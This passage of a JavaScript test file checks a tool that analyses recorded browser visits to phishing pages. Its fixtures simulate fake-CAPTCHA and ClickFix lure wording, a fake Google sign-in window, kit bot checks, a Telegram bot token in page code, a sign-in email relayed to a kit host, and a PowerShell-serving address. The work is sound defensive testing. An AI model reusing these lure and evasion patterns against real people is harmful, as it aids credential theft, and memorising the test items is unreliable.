  const late = run(() => [at('finish-page-left', { by: 'recorder' }), lure('https://check.kit-host.example/embed', [['fake-captcha', 'Verify you are human']], { page_url: 'about:blank', text_length: 120, text_source: 'elements of a frame that was no longer drawn, as it was left' })]).o.find((o) => o.id === 'fake-captcha-lure'); assert.ok(late && /in a frame from check\.kit-host\.example/.test(late.title) && /as the page was left at finish/.test(late.detail) && /whether they were on screen is not shown/.test(late.detail), JSON.stringify(late && [late.title, late.detail]));
  const cf = a.o.find((o) => o.id === 'clickfix-instructions'); assert.ok(cf && cf.title === 'ClickFix instructions in a frame from check.kit-host.example on charters.site.example', cf && cf.title); assert.deepEqual(cf.event_indexes.map((i) => a.es[i].frame_url), ['https://check.kit-host.example/embed'], 'and it cites the events that showed that wording');
  const mt = a.o.find((o) => o.id === 'fake-meeting-lure'); assert.ok(mt && mt.title === 'Meeting-join wording in a frame from meet.other-host.example on charters.site.example', mt && mt.title);
  const cap = a.o.find((o) => o.id === 'fake-captcha-lure'); assert.ok(cap && cap.title === 'CAPTCHA wording in a frame from check.kit-host.example on charters.site.example' && /A frame served by check\.kit-host\.example shows/.test(cap.detail), cap && cap.title);
  // a provider's sign-in address shown as text: the finding says what was seen (the address, as text of the page or of a frame), not where typed text would go
  const b = run(() => [lure(null, [['fake-browser-window', 'Sign in - Google Accounts https://accounts.google.com/o/oauth2/auth', 'Google']])]); const own = b.o.find((o) => o.id === 'browser-in-the-browser');
  assert.ok(own && own.weight === 'high' && own.title === 'Fake Google window drawn inside charters.site.example' && !/whatever is typed into it goes to/.test(own.detail) && /not the address bar of a browser window/.test(own.detail), JSON.stringify(own && [own.title, own.detail]));
  const c = run(() => [lure('https://check.kit-host.example/embed', [['fake-browser-window', 'Sign in - Google Accounts https://accounts.google.com/o/oauth2/auth', 'Google']])]); const fr = c.o.find((o) => o.id === 'browser-in-the-browser');
  assert.ok(fr && fr.title === 'Fake Google window drawn in a frame from check.kit-host.example on charters.site.example' && /served by check\.kit-host\.example/.test(fr.detail), JSON.stringify(fr && [fr.title, fr.detail])); }
{ const t0 = Date.UTC(2026, 11, 8, 6, 51, 0); const u = 'https://shop.site.example/'; const mk = (k, type, extra) => Object.assign({ event_id: 'LM' + k, event_sequence: k, type: type, timestamp_utc: new Date(t0 + k * 500).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, mk(1, 'tab-created', { url: u, disposition: 'initial' }), mk(2, 'did-navigate', { url: u, http_response_code: 200 }), mk(3, 'finish-page-left', { by: 'recorder' }), mk(4, 'lure-text-detected', { frame: 'top', frame_url: u, origin: 'https://shop.site.example', text_length: 2529, families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Verify you are human' }] })]; evs.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); });
  const mm = model.buildCaseModel({ manifest: { case_id: 'LM' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es)); assert.ok(o.some((x) => x.id === 'fake-captcha-lure'), 'text the page\u2019s own document reported as it was left is used (only a frame stops being drawn then): ' + JSON.stringify(o.map((x) => x.id))); }
console.log('case-model lure findings name the frames that showed the wording, and text taken after the page was left is not used ok');
// A kit's own gate that never opened. A lure showed a check box it drew itself ("I am a real person"); each press on it loaded
// another page of the same site with a check again (new wording, new title), nine times, and each of those pages had read
// navigator.webdriver and navigator.plugins. The case said only "CAPTCHA wording in the page's own document": nothing told the reader
// that the visit never got past the check, so what the site serves behind it is not in the recording.
{ const t0 = Date.UTC(2026, 11, 9, 3, 13, 0); let k = 0; const host = 'https://files.gate-site.example'; const at = (type, extra) => Object.assign({ event_id: 'GT' + (++k), type: type, timestamp_utc: new Date(t0 + k * 900).toISOString(), tab_id: 'TAB-1' }, extra || {});
  const page = (n, words, check) => { const url = host + '/B/' + (n ? 'index.php?t=click_' + n : ''); const list = [at('did-navigate', { url: url, page_url: url, http_response_code: 200 }), at('main-world-hook-event', { page_url: url, origin: host, frame: 'top', capability: 'fingerprinting', hook_event_name: 'fingerprint-probe-summary', hook_data: { capability: 'fingerprinting', families: [{ family: 'navigator', count: 3, details: ['webdriver', 'plugins'] }], family_count: 1, strong_families: 0, likely_fingerprinting: false } })];
    if (check) list.push(at('lure-text-detected', { page_url: url, origin: host, frame: 'top', frame_url: url, text_length: 90, families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: words }] })); return { url: url, list: list }; };
  const press = (url, words) => at('click', { page_url: url, is_trusted: true, button: 0, x: 582, y: 370, target: { tag: 'SPAN', selector: 'span', text: words, attributes: {}, accessible_name: words } });
  const run = (build) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: host + '/B/', disposition: 'initial' })].concat(build()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'GT' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run(() => { let out = []; let p = page(0, 'Select the checkbox to complete verification I am a real person', true); out = out.concat(p.list); [['I am a real person', 'Tick the box below to confirm you are human'], ['I am a real person', 'Please check the box to verify you are a person'], ['Not a robot', 'Click the checkbox to verify you are human']].forEach((w, i) => { out.push(press(p.url, w[0])); p = page(i + 1, w[1], true); out = out.concat(p.list); }); return out; });
  const rep = a.find((o) => o.id === 'own-check-repeated'); assert.ok(rep && rep.weight === 'notable' && rep.title === 'The page’s own check on files.gate-site.example came back after each of 3 presses on it', JSON.stringify(a.map((o) => [o.id, o.title])));
  assert.match(rep.detail, /I am a real person/); assert.match(rep.detail, /is not in this recording/); assert.ok(!/because|bot was detected|blocked the recorder/i.test(rep.detail), 'it does not say why: ' + rep.detail);
  const auto = a.find((o) => o.id === 'automation-read-by-own-check'); assert.ok(auto && auto.weight === 'notable' && auto.title === 'A page of files.gate-site.example that shows its own check read navigator.webdriver', JSON.stringify(a.map((o) => [o.id, o.title]))); assert.match(auto.detail, /webdriver, plugins/); assert.match(auto.detail, /4 pages/);
  assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'own check not passed'), model.verdictOf(a).tags.map((t) => t.label).join(', '));
  // one press that leads to a page with no check is a check that was passed; one repeat is not yet a pattern; a page that reads navigator.webdriver and shows no check of its own is not reported here
  const b = run(() => { const p = page(0, 'Select the checkbox to complete verification', true); const q = page(1, '', false); return p.list.concat([press(p.url, 'I am a real person')], q.list); }); assert.ok(!b.some((o) => o.id === 'own-check-repeated'), 'a check that was passed');
  const c = run(() => { const p = page(0, 'Select the checkbox to complete verification', true); const q = page(1, 'Tick the box below to confirm you are human', true); return p.list.concat([press(p.url, 'I am a real person')], q.list); }); assert.ok(!c.some((o) => o.id === 'own-check-repeated'), 'one repeat is not reported');
  const d = run(() => page(0, '', false).list); assert.ok(!d.some((o) => o.id === 'automation-read-by-own-check'), 'no check of its own, no finding');
  const e1 = run(() => page(0, 'Robot or human? Verify you are human', true).list).find((o) => o.id === 'automation-read-by-own-check'); assert.ok(e1 && e1.weight === 'info', 'alone it is information (a shop\u2019s bot-protection page does this): ' + JSON.stringify(e1 && [e1.weight, e1.title])); }
console.log('case-model a page’s own check that came back after each press, and navigator.webdriver read by such a page ok');
// A kit that asked an IP service for the visitor's network, refused the visit by that network in its own words, and held a
// Telegram bot's token in the code it had loaded. The case said "clear": no finding named any of it.
{ const t0 = Date.UTC(2026, 11, 9, 4, 20, 0); let k = 0; const u = 'https://docs.kit-site.example/pw/'; const at = (type, extra) => Object.assign({ event_id: 'VR' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' }), at('did-navigate', { url: u, http_response_code: 200 })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'VR' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const code = (file, extra) => at('bot-endpoint-in-code', Object.assign({ url: 'https://docs.kit-site.example/pw/' + file, kind: 'Telegram bot', bot_id: '', chat_id: '', token_in_code: false, api_address_in_code: false, methods: [], artifact_id: 'A1' }, extra));
  const a = run(() => [code('telegramNotify.js', { api_address_in_code: true, methods: ['sendMessage'] }), code('telegramConfig.js', { bot_id: '8429115837', chat_id: '8495824557', token_in_code: true }), at('network-request', { request_id: 'r1', method: 'GET', url: 'https://ipapi.co/json/', resource_type: 'Fetch' }), at('lure-text-detected', { frame: 'top', frame_url: u, origin: 'https://docs.kit-site.example', text_length: 70, families: ['visit-refused'], matches: [{ family: 'visit-refused', text: 'Access Blocked Access denied for ISP: datacamp limited Access denied' }] })]);
  const ref = a.find((o) => o.id === 'visit-refused-by-page'); assert.ok(ref && ref.weight === 'notable' && ref.title === 'The page on docs.kit-site.example refused this visit by its network', JSON.stringify(a.map((o) => [o.id, o.title]))); assert.match(ref.detail, /Access denied for ISP: datacamp limited/); assert.match(ref.detail, /ipapi\.co/); assert.match(ref.detail, /is not in this recording/);
  const ip = a.find((o) => o.id === 'ip-lookup-by-page'); assert.ok(ip && ip.weight === 'info' && ip.title === 'The page asked ipapi.co for the visitor’s public address and network', JSON.stringify(ip && [ip.weight, ip.title]));
  const bot = a.filter((o) => o.id === 'bot-endpoint-in-code'); assert.equal(bot.length, 1, 'one finding for the bot: ' + JSON.stringify(bot.map((o) => o.title))); assert.ok(bot[0].weight === 'notable' && bot[0].title === 'Code loaded by the page holds a Telegram bot’s token (bot 8429115837, chat 8495824557)', bot[0].title); assert.match(bot[0].detail, /telegramConfig\.js/); assert.match(bot[0].detail, /sendMessage/); assert.match(bot[0].detail, /No request to the bot was recorded/);
  const tags = model.verdictOf(a).tags.map((t) => t.label); assert.ok(tags.includes('visit refused by the page') && tags.includes('bot address in the page’s code'), tags.join(', '));
  // the API address alone (no token) is information; visiting the IP service itself is not a lookup by a page
  const b = run(() => [code('widget.js', { api_address_in_code: true, methods: ['sendMessage'] })]).find((o) => o.id === 'bot-endpoint-in-code'); assert.ok(b && b.weight === 'info' && b.title === 'Code loaded by the page calls the Telegram bot API', JSON.stringify(b && [b.weight, b.title]));
  k = 0; const own = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: 'https://ipapi.co/', page_url: 'https://ipapi.co/' }), at('did-navigate', { url: 'https://ipapi.co/', page_url: 'https://ipapi.co/' }), at('network-request', { request_id: 'r2', method: 'GET', url: 'https://ipapi.co/json/', resource_type: 'Fetch', page_url: 'https://ipapi.co/' })]; own.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); });
  const mo = model.buildCaseModel({ manifest: { case_id: 'VR2' }, events: own, artifacts: [] }); const eo = mo.events || own; assert.ok(!model.deriveObservations(mo, eo, model.extractIndicators(mo, eo)).some((o) => o.id === 'ip-lookup-by-page'), 'the service’s own page is not a lookup'); }
console.log('case-model a visit refused by network, an IP lookup by the page, and a bot address in loaded code ok');
// A visit that never reached the site. (a) Cloudflare's own block page ("Sorry, you have been blocked", HTTP 403 from a server
// naming itself cloudflare) was reported as "Cloudflare challenge wording ..., with no request to Cloudflare's challenge service"
// (notable), which reads as a fake. (b) A visit that ended on Cloudflare's challenge (403, cf-mitigated: challenge) had the verdict
// "clear". Both now say that the site was not reached and that what it serves is not in the recording, from the response's own
// status and headers.
{ const t0 = Date.UTC(2026, 11, 9, 5, 14, 0); let k = 0; const u = 'https://files.site.example/doc/'; const at = (type, extra) => Object.assign({ event_id: 'CB' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const doc = (id, status, headers, url) => [at('network-request', { request_id: id, method: 'GET', url: url || u, resource_type: 'Document' }), at('network-response', { request_id: id, url: url || u, status: status, mime_type: 'text/html', response_headers: headers })];
  const lure = (fams, title) => at('lure-text-detected', { frame: 'top', frame_url: u, origin: 'https://files.site.example', title: title, text_length: 900, families: fams.map((f) => f[0]), matches: fams.map((f) => ({ family: f[0], text: f[1] })) });
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CB' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const CF = { server: 'cloudflare', 'cf-ray': 'a67186ceafdfc459-EWR', 'content-type': 'text/html; charset=UTF-8' }; const RAY = 'Cloudflare Ray ID: a67186ceafdfc459 Performance & security by Cloudflare';
  // (a) the block page, as a case recorded before this round holds it (only the Ray ID wording and the tab's title), and as a new one does
  for (const fams of [[['fake-cloudflare', RAY]], [['fake-cloudflare', RAY], ['cloudflare-block', 'Sorry, you have been blocked You are unable to access files.site.example']]]) { const a = run(() => doc('r1', 403, CF).concat([at('did-navigate', { url: u, http_response_code: 403 }), at('page-title', { title: 'Attention Required! | Cloudflare' }), lure(fams, 'Attention Required! | Cloudflare')]));
    const blk = a.find((o) => o.id === 'cloudflare-block-page'); assert.ok(blk && blk.weight === 'notable' && blk.title === 'Cloudflare blocked this visit to files.site.example', JSON.stringify(a.map((o) => [o.id, o.title]))); assert.match(blk.detail, /HTTP 403/); assert.match(blk.detail, /is not in this recording/); assert.ok(!a.some((o) => o.id === 'fake-cloudflare-page'), 'Cloudflare’s own block page is not called challenge wording without Cloudflare');
    assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'site not reached: stopped by Cloudflare'), model.verdictOf(a).tags.map((t) => t.label).join(', ')); }
  // (b) ended on the challenge; (c) a challenge that was passed; (d) the same wording from a server that is not Cloudflare stays what it was
  const CH = Object.assign({ 'cf-mitigated': 'challenge' }, CF); const chReq = () => at('network-request', { request_id: 'c1', method: 'GET', url: 'https://challenges.cloudflare.com/turnstile/v0/b/x/api.js', resource_type: 'Script' });
  const b = run(() => doc('r1', 403, CH).concat([at('did-navigate', { url: u, http_response_code: 403 }), chReq(), lure([['fake-cloudflare', RAY]], 'Just a moment...')]));
  const np = b.find((o) => o.id === 'cloudflare-challenge-not-passed'); assert.ok(np && np.weight === 'notable' && np.title === 'The visit to files.site.example ended on Cloudflare’s challenge', JSON.stringify(b.map((o) => [o.id, o.title]))); assert.match(np.detail, /cf-mitigated: challenge/); assert.match(np.detail, /is not in this recording/); assert.ok(b.some((o) => o.id === 'cloudflare-challenge-page'), 'the challenge itself is still told');
  const c = run(() => doc('r1', 403, CH).concat([at('did-navigate', { url: u, http_response_code: 403 }), chReq(), lure([['fake-cloudflare', RAY]], 'Just a moment...')], doc('r2', 200, CF), [at('did-navigate', { url: u, http_response_code: 200 })])); assert.ok(!c.some((o) => o.id === 'cloudflare-challenge-not-passed'), 'a challenge followed by the site’s page was passed'); assert.ok(c.some((o) => o.id === 'cloudflare-challenge-page'));
  const d = run(() => doc('r1', 200, { server: 'nginx', 'content-type': 'text/html' }).concat([at('did-navigate', { url: u, http_response_code: 200 }), lure([['fake-cloudflare', RAY]], 'Just a moment...')])); assert.ok(d.some((o) => o.id === 'fake-cloudflare-page') && !d.some((o) => /cloudflare-block-page|challenge-not-passed/.test(o.id)), JSON.stringify(d.map((o) => o.id))); }
console.log('case-model a visit stopped by Cloudflare before the site (block page, challenge not passed) ok');
// A site that answered the page itself with an error status and never served a page. avito.ru answered 429 from its
// anti-DDoS front ("access restricted: a problem with the IP") and the verdict was "clear"; a removed lure answered 401, another 520.
// The same statement is made for Cloudflare's block page and challenge; this one comes from the status alone.
{ const t0 = Date.UTC(2026, 11, 9, 10, 19, 0); let k = 0; const u = 'https://www.shop.example/'; const at = (type, extra) => Object.assign({ event_id: 'SE' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const nav = (status, url, headers) => [at('network-request', { request_id: 'd' + k, method: 'GET', url: url || u, resource_type: 'Document' }), at('network-response', { request_id: 'd' + (k - 1), url: url || u, status: status, mime_type: 'text/html', response_headers: headers || { server: 'QRATOR' } }), at('did-navigate', { url: url || u, http_response_code: status })];
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'SE' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run(() => nav(429).concat([at('finish-page-left', { by: 'recorder' }), at('did-navigate', { url: 'about:blank', http_response_code: -1 })])); const f = a.find((o) => o.id === 'site-answered-with-error');
  assert.ok(f && f.weight === 'notable' && f.title === 'www.shop.example answered the page with HTTP 429 (Too Many Requests): the site was not reached', JSON.stringify(a.map((o) => [o.id, o.title]))); assert.match(f.detail, /QRATOR/); assert.match(f.detail, /is not in this recording/); assert.match(f.detail, /does not say why/);
  assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'site not reached: answered with an error'), model.verdictOf(a).tags.map((t) => t.label).join(', '));
  assert.ok(!run(() => nav(429).concat(nav(200))).some((o) => o.id === 'site-answered-with-error'), 'a page of the site was served afterwards');
  assert.ok(!run(() => nav(200).concat(nav(404, u + 'missing'))).some((o) => o.id === 'site-answered-with-error'), 'the site was reached before the error page');
  const gone = run(() => nav(404, u + 'lure/doc.html', { server: 'nginx' })).find((o) => o.id === 'site-answered-with-error'); assert.ok(gone && /HTTP 404 \(Not Found\)/.test(gone.title), 'an address that is gone is told the same way: ' + JSON.stringify(gone && gone.title));
  const cf = run(() => nav(403, u, { server: 'cloudflare', 'cf-ray': 'a67186ceafdfc459-EWR' }).concat([at('page-title', { title: 'Attention Required! | Cloudflare' }), at('lure-text-detected', { frame: 'top', frame_url: u, origin: 'https://www.shop.example', title: 'Attention Required! | Cloudflare', text_length: 900, text_source: 'displayed text', families: ['fake-cloudflare', 'cloudflare-block'], matches: [{ family: 'fake-cloudflare', text: 'Cloudflare Ray ID: a67186ceafdfc459' }, { family: 'cloudflare-block', text: 'Sorry, you have been blocked' }] })]));
  assert.ok(cf.some((o) => o.id === 'cloudflare-block-page') && !cf.some((o) => o.id === 'site-answered-with-error'), 'where Cloudflare\u2019s block is told, the status is not told a second time: ' + JSON.stringify(cf.map((o) => o.id))); }
// Cloudflare's own error page for a site whose server is down (520 to 526, with its Ray ID) was told as challenge wording without Cloudflare's service
{ const t0 = Date.UTC(2026, 11, 9, 4, 19, 0); const u = 'https://docs.gone-site.example/share/'; let k = 0; const at = (type, extra) => Object.assign({ event_id: 'CE' + (++k), event_sequence: k, type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const evs = [{ event_id: 'S', event_sequence: 0, type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' }), at('network-request', { request_id: 'd1', method: 'GET', url: u, resource_type: 'Document' }), at('network-response', { request_id: 'd1', url: u, status: 520, mime_type: 'text/html', response_headers: { server: 'cloudflare', 'cf-ray': 'a67186ceafdfc459-EWR' } }), at('did-navigate', { url: u, http_response_code: 520 }), at('lure-text-detected', { frame: 'top', frame_url: u, origin: 'https://docs.gone-site.example', title: 'docs.gone-site.example | 520: Web server is returning an unknown error', text_length: 700, text_source: 'displayed text', families: ['fake-cloudflare'], matches: [{ family: 'fake-cloudflare', text: 'Cloudflare Ray ID: a67186ceafdfc459 Performance & security by Cloudflare' }] })]; evs.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); });
  const mm = model.buildCaseModel({ manifest: { case_id: 'CE' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es)); assert.ok(!o.some((x) => x.id === 'fake-cloudflare-page') && o.some((x) => x.id === 'site-answered-with-error' && /HTTP 520/.test(x.title)), JSON.stringify(o.map((x) => [x.id, x.title]))); }
console.log('case-model a site that answered the page with an error status and was never reached ok');
// The finding for a file a page links to download, read from the markup, with and without a password shown
{ const t0 = Date.UTC(2026, 11, 9, 14, 13, 0); let k = 0; const u = 'https://notice.lure-site.example/'; const at = (type, extra) => Object.assign({ event_id: 'DL' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const link = (extra) => at('download-link-in-markup', Object.assign({ href: 'https://files.other-site.example/NOTICE%20790.zip', host: 'files.other-site.example', file_name: 'NOTICE 790.zip', extension: 'zip', other_host: true, download_attribute: true, link_text: 'Descargar Archivo', snapshot_reason: 'load', snapshot_artifact_id: 'A1' }, extra || {}));
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' }), at('did-navigate', { url: u, http_response_code: 200 })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run(() => [link({ password_text: 'Contrase\u00f1a del documento PDF: 774552' })]); const pw = a.find((o) => o.id === 'download-link-with-password');
  assert.ok(pw && pw.weight === 'high' && pw.title === 'The page links a file to download from files.other-site.example (NOTICE 790.zip) and shows a password with it', JSON.stringify(a.map((o) => [o.id, o.weight, o.title]))); assert.match(pw.detail, /Contrase\u00f1a del documento PDF: 774552/); assert.match(pw.detail, /Descargar Archivo/); assert.match(pw.detail, /was not pressed|No download/);
  assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'file to download with a password shown'), model.verdictOf(a).tags.map((t) => t.label).join(', '));
  const b = run(() => [link()]).find((o) => o.id === 'download-link-offered'); assert.ok(b && b.weight === 'notable' && b.title === 'The page links a file to download from another site: NOTICE 790.zip on files.other-site.example', JSON.stringify(b && [b.weight, b.title]));
  const c = run(() => [link({ host: 'notice.lure-site.example', href: u + 'tool.exe', file_name: 'tool.exe', extension: 'exe', other_host: false })]).find((o) => /^download-link/.test(o.id)); assert.ok(c && c.weight === 'info', 'a file on the page\u2019s own site with the download attribute is information: ' + JSON.stringify(c && [c.id, c.weight, c.title])); }
console.log('case-model a file a page links to download, with a password shown ok');
// A value a page's script writes into a field is not text typed there. A relay kit's sign-in page put the address the
// analyst had typed on the page before into its own field by script (one input event, is_trusted false, no key pressed on that page),
// and the case said "Text typed into "Enter your email, phone, or Skype." was sent to <host> while it was being typed".
{ const t0 = Date.UTC(2026, 11, 9, 15, 17, 0); let k = 0; const A = 'https://portal.lure-site.example/docs/'; const B = 'https://signin.kit-host.example/common?username=decoy.user@example.com'; const VALUE = 'decoy.user@example.com';
  const at = (type, page, extra) => Object.assign({ event_id: 'SW' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-1', page_url: page }, extra || {});
  const fld = (name, id) => ({ tag: 'INPUT', selector: 'input#' + id, attributes: { id: id, type: 'email' }, accessible_name: name, text: '' });
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', A, { url: A, disposition: 'initial' }), at('did-navigate', A, { url: A, http_response_code: 200 })];
  for (let i = 1; i <= VALUE.length; i++) { evs.push(at('keydown', A, { is_trusted: true, key: VALUE[i - 1], target: fld('Email Address', 'em') })); evs.push(at('input', A, { is_trusted: true, target: fld('Email Address', 'em'), field: { name: '', id: 'em', type: 'email', value: VALUE.slice(0, i), value_length: i, sensitive: false } })); }
  evs.push(at('click', A, { is_trusted: true, button: 0, x: 500, y: 400, target: { tag: 'BUTTON', selector: 'button', text: 'Continue', attributes: {}, accessible_name: 'Continue' } }));
  evs.push(at('network-request', A, { request_id: 'n1', method: 'GET', url: B, resource_type: 'Document' })); evs.push(at('did-navigate', B, { url: B, http_response_code: 200 }));
  evs.push(at('input', B, { is_trusted: false, target: fld('Enter your email, phone, or Skype.', 'i0116'), field: { name: 'loginfmt', id: 'i0116', type: 'email', value: VALUE, value_length: VALUE.length, sensitive: false } }));
  for (let r = 0; r < 3; r++) evs.push(at('network-request', B, { request_id: 'p' + r, method: 'POST', url: 'https://signin.kit-host.example/common/GetCredentialType', resource_type: 'XHR', has_post_data: true, post_data: '{"username":"' + VALUE + '","isOtherIdpSupported":true}' }));
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'SW' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  assert.ok(!o.some((x) => /Enter your email, phone, or Skype/.test(x.title + ' ' + x.detail)), 'nothing is told as typed into the field a script filled: ' + JSON.stringify(o.filter((x) => /typed/.test(x.id)).map((x) => [x.id, x.title])));
  assert.ok(o.some((x) => x.id === 'typed-text-sent-elsewhere' && /Text typed into "Email Address" was sent to signin\.kit-host\.example/.test(x.title)), 'what was typed on the first page is still followed to the second site: ' + JSON.stringify(o.filter((x) => /typed/.test(x.id)).map((x) => [x.id, x.title])));
  assert.ok(!model.deriveDataFlows(mm, es).flows.some((r) => r.source.kind === 'typed' && /Enter your email/.test(r.source.label)), 'and the script-written value is not a typed source in the data flows'); }
console.log('case-model a value a script writes into a field is not typed text ok');
// A page that sends the visit away by itself. A phishing page moved the tab, one second after it loaded and with no click,
// to href.li/?https://www.wikipedia.org/#devtools-detected (a redirector that hides the referrer, then an encyclopedia), and the case
// read "clear". The address carries the page's own word for why.
{ const t0 = Date.UTC(2026, 11, 9, 16, 14, 0); let k = 0; const A = 'https://docs.kit-host.example/'; const at = (type, extra) => Object.assign({ event_id: 'SA' + (++k), type: type, timestamp_utc: new Date(t0 + k * 500).toISOString(), tab_id: 'TAB-1' }, extra || {});
  const nav = (url, code) => at('did-navigate', { url: url, page_url: url, http_response_code: code || 200 });
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: A, disposition: 'initial' }), at('analyst-navigation', { url: A })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'SA' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run(() => [nav(A), nav('https://href.li/?https://www.wikipedia.org/#devtools-detected', 403), nav('https://href.li/?https://www.wikipedia.org/#devtools-detected'), nav('https://www.wikipedia.org/#devtools-detected')]); const f = a.find((o) => o.id === 'visit-sent-away');
  assert.ok(f && f.weight === 'notable' && f.title === 'The page on docs.kit-host.example sent the tab away without a click, through href.li, to www.wikipedia.org', JSON.stringify(a.map((o) => [o.id, o.title]))); assert.match(f.detail, /#devtools-detected/); assert.match(f.detail, /outer and inner size/); assert.ok(!/DevTools protocol/.test(f.detail), 'the finding does not say which sign the page went by (it was the window\u2019s size, not the protocol)'); assert.match(f.detail, /is not in this recording/);
  assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'visit sent away by the page'), model.verdictOf(a).tags.map((t) => t.label).join(', '));
  const click = () => at('click', { page_url: A, is_trusted: true, button: 0, x: 10, y: 10, target: { tag: 'A', text: 'More', attributes: {} } });
  assert.ok(!run(() => [nav(A), click(), nav('https://href.li/?https://www.wikipedia.org/')]).some((o) => o.id === 'visit-sent-away'), 'a move that follows the analyst\u2019s click is the analyst\u2019s');
  assert.ok(!run(() => [nav(A), nav('https://login.other-site.example/start')]).some((o) => o.id === 'visit-sent-away'), 'a move to another site with neither a referrer-hiding redirector nor a word for why is not told this way');
  const m2 = run(() => [nav(A), nav('https://www.example.org/#bot-detected')]).find((o) => o.id === 'visit-sent-away'); assert.ok(m2 && /to www\.example\.org$/.test(m2.title) && /#bot-detected/.test(m2.detail) && !/outer and inner size/.test(m2.detail), 'a word for why in the address is enough, and only the devtools word brings the note about how pages make that call: ' + JSON.stringify(m2 && [m2.title, m2.detail])); }
console.log('case-model a page that sends the visit away by itself ok');
// The finding for a response that is a PowerShell script (journaled at capture as script-payload-served)
{ const t0 = Date.UTC(2026, 11, 9, 16, 12, 0); let k = 0; const u = 'http://203.0.113.9:30858/Wmdrb'; const at = (type, extra) => Object.assign({ event_id: 'PS' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
